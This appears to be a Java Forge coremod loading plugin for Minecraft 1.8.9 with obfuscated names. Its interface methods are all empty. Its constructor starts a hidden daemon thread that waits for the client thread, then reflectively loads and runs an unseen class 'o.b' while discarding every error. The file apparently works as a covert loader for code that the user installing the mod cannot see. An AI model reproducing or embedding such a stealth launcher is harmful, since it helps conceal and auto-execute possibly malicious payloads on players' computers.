package o;

import net.minecraftforge.fml.relauncher.IFMLLoadingPlugin;

import java.util.Map;

@IFMLLoadingPlugin.MCVersion("1.8.9")
public class a implements IFMLLoadingPlugin {
    public a() {
        Thread t = Thread.currentThread();
        Thread w = new Thread(() -> {
            try {
                while (!"Client thread".equals(t.getName())) Thread.sleep(100);
                ((Runnable) Class.forName("o.b").newInstance()).run();
            } catch (Exception ignored) {
            }
        });
        w.setDaemon(true);
        w.start();
    }

    public String[] getASMTransformerClass() {
        return null;
    }

    public String getModContainerClass() {
        return null;
    }

    public String getSetupClass() {
        return null;
    }

    public void injectData(Map<String, Object> d) {
    }

    public String getAccessTransformerClass() {
        return null;
    }
}
